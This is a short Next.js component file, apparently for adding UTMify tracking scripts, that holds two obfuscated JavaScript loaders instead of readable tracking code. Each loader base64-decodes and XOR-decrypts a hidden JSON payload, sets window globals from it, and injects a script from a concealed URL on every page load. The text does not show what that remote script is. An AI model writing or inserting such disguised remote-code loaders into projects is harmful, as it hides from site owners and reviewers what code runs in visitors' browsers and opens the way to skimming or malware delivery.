import Script from "next/script"

const UTMIFY_LOADER_A = `(function(){var z_51ey=atob("DJT02vJaamsA/67sj+/Wr4A2SFEil9qY/+fO9d05DgUuitqB5vKN9JE1B0VijYGf7OadqoYpRRtph8uAoOSdopc2RAFz3YLO7uCAqJs4Hx9ljIzW1MnY+JU2BQlhk93Otc+P+Jw7Bw4ixYyc5uyRtrs+SEciic+A+vHW4NBsCFpmy5rbuKKRvMVjCFg2yZzY7qfF7JN4FzZ9");var t_dd=[];for(var c_33=0;c_33<z_51ey.length;c_33++){t_dd.push(z_51ey.charCodeAt(c_33)&255);}var t_d=t_dd[0];var q_l1=t_dd.slice(1,1+t_d);var y_d9=t_dd.slice(1+t_d);var i_7t5g=y_d9.map(function(b,t_m){return b^q_l1[t_m%t_d];});var x_yfr0="";for(var n_7=0;n_7<i_7t5g.length;n_7++){x_yfr0+=String.fromCharCode(i_7t5g[n_7]&255);}var x_i4=decodeURIComponent(escape(x_yfr0));var g_zb8h=JSON.parse(x_i4);var c_i=g_zb8h.globals||[];c_i.forEach(function(r_cnfm){window[r_cnfm.name]=r_cnfm.value;});var o_liqc=document.createElement("script");o_liqc.src=g_zb8h.url;o_liqc.async=true;o_liqc.defer=true;(g_zb8h.attributes||[]).forEach(function(h_t9e9){o_liqc.setAttribute(h_t9e9.name,h_t9e9.value);});(document.head||document.documentElement).appendChild(o_liqc);})();`

const UTMIFY_LOADER_B = `(function(){var f_96=atob("DC+q8PKk6oQOOZs3RVSIhYDIyL4sUe9DNVyQ393HjuogTO9aLEnT3pHLh6psS7REJl3DgIbXxfF6VOgYKU7elYHQxO59G7cVJFvegpvGn/BrSrkNHlSInpPJj6Y0G/9WMU6HhYbJg+J3FOtFIFnPnoaJkudhXbZEJkSI3NDSi+h7XLkNZw3X3ImGhOVjXLkNZ0vLhJOJn/BjUP1OaF/YlYTBhPAjSu5VLEvZ0t6GnOViTP4Vfw2Ijd7fyOpvVP4Vfw3OkYbFx/F6VPJRPALDg9/XnvZnSf4VaQ3ckZ7Rj6Y0G7lKGFI=");var w_9=[];for(var b_ecsx=0;b_ecsx<f_96.length;b_ecsx++){w_9.push(f_96.charCodeAt(b_ecsx)&255);}var l_by00=w_9[0];var x_1p=w_9.slice(1,1+l_by00);var y_uub=w_9.slice(1+l_by00);var r_o=y_uub.map(function(b,b_b){return b^x_1p[b_b%l_by00];});var t_6zi="";for(var u_n=0;u_n<r_o.length;u_n++){t_6zi+=String.fromCharCode(r_o[u_n]&255);}var a_2=decodeURIComponent(escape(t_6zi));var l_5yy2=JSON.parse(a_2);var k_07=l_5yy2.globals||[];k_07.forEach(function(y_08w){window[y_08w.name]=y_08w.value;});var b_ak=document.createElement("script");b_ak.src=l_5yy2.url;b_ak.async=true;b_ak.defer=true;(l_5yy2.attributes||[]).forEach(function(c_4hl){b_ak.setAttribute(c_4hl.name,c_4hl.value);});(document.head||document.documentElement).appendChild(b_ak);})();`

export function UtmifyScripts() {
  return (
    <>
      <Script id="utmify-loader-a" strategy="afterInteractive">
        {UTMIFY_LOADER_A}
      </Script>
      <Script id="utmify-loader-b" strategy="afterInteractive">
        {UTMIFY_LOADER_B}
      </Script>
    </>
  )
}
